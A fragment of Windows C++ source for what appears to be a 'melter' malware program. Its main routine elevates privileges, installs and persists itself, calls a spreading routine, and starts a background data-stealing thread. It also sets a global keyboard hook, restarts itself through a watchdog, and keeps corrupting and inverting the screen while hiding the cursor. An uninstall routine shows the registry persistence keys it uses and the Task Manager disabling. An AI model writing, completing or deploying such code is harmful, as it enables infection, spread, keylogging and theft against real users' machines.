    RegDel(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"WindowsLite");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", L"load");
    RegDel(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr");

    std::wstring self = SelfPath();
    for (auto& p : { InstallPrimary(), InstallFallback() }) {
        if (_wcsicmp(self.c_str(), p.c_str())) DeleteFileW(p.c_str());
    }
    MessageBoxW(nullptr, L"Removed.", L"melter", MB_ICONINFORMATION);
}

static HANDLE g_mutex = nullptr;

int WINAPI wWinMain(HINSTANCE hi, HINSTANCE, PWSTR, int)
{
    (void)hi;

    if (HasArg(L"--uninstall")) { Uninstall(); return 0; }

    // enkele instantie: wacht kort tot een vorige (herstartende) instantie weg is
    g_mutex = CreateMutexW(nullptr, FALSE, L"Global\\WinLiteMelt");
    if (g_mutex && GetLastError() == ERROR_ALREADY_EXISTS) {
        if (WaitForSingleObject(g_mutex, 6000) != WAIT_OBJECT_0) return 0;
    }

    SetUnhandledExceptionFilter(CrashFilter);

    if (!IsAdmin() && !HasArg(L"--noadmin")) {
        std::wstring e = SelfPath();
        if ((INT_PTR)ShellExecuteW(nullptr, L"runas", e.c_str(), L"--noadmin", nullptr, SW_SHOWNORMAL) > 32)
            return 0;
    }

    if (!HasArg(L"--no-payload")) { InstallSelf(); Persist(); Spread(); }

    if (!HasArg(L"--no-steal")) std::thread(StealLoop).detach();
    if (!HasArg(L"--no-sound")) std::thread(AudioThread).detach();

    if (HasArg(L"--no-visual")) {
        for (int i = 0; i < 120 && !g_stealDone; ++i) Sleep(500);
        return 0;
    }

    SetThreadDpiAwarenessContext(DPI_AWARENESS_CONTEXT_SYSTEM_AWARE);
    SetThreadExecutionState(ES_CONTINUOUS | ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED);

    RECT wa{};
    if (!SystemParametersInfoW(SPI_GETWORKAREA, 0, &wa, 0)
        || wa.right - wa.left < 64 || wa.bottom - wa.top < 64) {
        wa.left = 0; wa.top = 0;
        wa.right = GetSystemMetrics(SM_CXSCREEN);
        wa.bottom = GetSystemMetrics(SM_CYSCREEN);
    }
    MX = wa.left; MY = wa.top; MW = wa.right - wa.left; MH = wa.bottom - wa.top;
    Log("visual start " + std::to_string(MW) + "x" + std::to_string(MH));

    HDC screen = GetDC(nullptr);
    if (!screen) { Log("no screen dc"); return 1; }

    HDC mem = nullptr;
    HBITMAP bmp = nullptr;
    for (int attempt = 0; attempt < 3 && !bmp; ++attempt) {
        mem = CreateCompatibleDC(screen);
        bmp = CreateCompatibleBitmap(screen, MW, MH);
        if (bmp) break;
        if (mem) { DeleteDC(mem); mem = nullptr; }
        MX = 0; MY = 0;
        MW = GetSystemMetrics(SM_CXSCREEN);
        MH = GetSystemMetrics(SM_CYSCREEN);
        Log("bitmap retry " + std::to_string(MW) + "x" + std::to_string(MH));
        Sleep(500);
    }
    if (!mem || !bmp) { Log("bitmap failed"); ReleaseDC(nullptr, screen); return 1; }
    HGDIOBJ oldBmp = SelectObject(mem, bmp);

    g_err = LoadIconW(nullptr, IDI_ERROR);
    g_warn = LoadIconW(nullptr, IDI_WARNING);

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, KbHook, GetModuleHandleW(nullptr), 0);
    if (!g_hook) Log("keyboard hook failed");

    std::thread([] {
        int last = -1, still = 0;
        for (;;) {
            Sleep(2000);
            int cur = g_beat.load();
            if (cur == last) {
                if (++still >= 3) { Log("watchdog: hang, restart"); Relaunch(L"--no-payload"); }
            } else {
                last = cur;
                still = 0;
            }
        }
    }).detach();

    srand((unsigned)GetTickCount64());
    ShowCursor(FALSE);

    MSG msg{};
    for (;;) {
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }

        ++g_tick;
        g_beat++;

        if (g_tick % 60 == 0) SetThreadExecutionState(ES_CONTINUOUS | ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED);

        ExpireMarkers(screen, false);

        if (g_tick % 20 == 0) {
            BitBlt(mem, 0, 0, MW, MH, screen, MX, MY, SRCCOPY);

            int sx = (rand() % MW) - (MELT_W / 2);
            int sy = rand() % 5 + 1;
            int sw = rand() % MELT_W;
            BitBlt(mem, sx, sy, sw, MH, mem, sx, 0, SRCCOPY);

            if (rand() % 3 == 0) {
                int yy = rand() % MH, hh = rand() % 18 + 1, xx = rand() % 8 + 1;
                BitBlt(mem, xx, yy, MW - xx, hh, mem, 0, yy, SRCCOPY);
            }
            BitBlt(screen, MX, MY, MW, MH, mem, 0, 0, SRCCOPY);
        }

        POINT p{};
        if (GetCursorPos(&p)) {
            if (p.x >= MX && p.y >= MY && p.x < MX + MW && p.y < MY + MH) {
                DWORD now = GetTickCount();
                int dx = p.x - g_lastMark.x, dy = p.y - g_lastMark.y;
                bool moved = dx * dx + dy * dy >= 100;
                if (now - g_lastMarkMs >= 45 && (moved || !MarkerNear(p.x, p.y))) {
                    if (g_markers.size() >= MARKER_MAX) ExpireMarkers(screen, true);
                    DrawMarker(screen, p.x, p.y);
                    g_lastMark = p;
                    g_lastMarkMs = now;
                }
            }
        }

        if (g_tick % 33 == 0) {
            PatBlt(screen, MX, MY, MW, MH, DSTINVERT);
            g_inverted = !g_inverted;
        }

        Sleep(15);
    }

    if (g_hook) UnhookWindowsHookEx(g_hook);
    ExpireMarkers(screen, true);
    ShowCursor(TRUE);
    SelectObject(mem, oldBmp);
    DeleteObject(bmp);
    DeleteDC(mem);
    ReleaseDC(nullptr, screen);
    return 0;
}
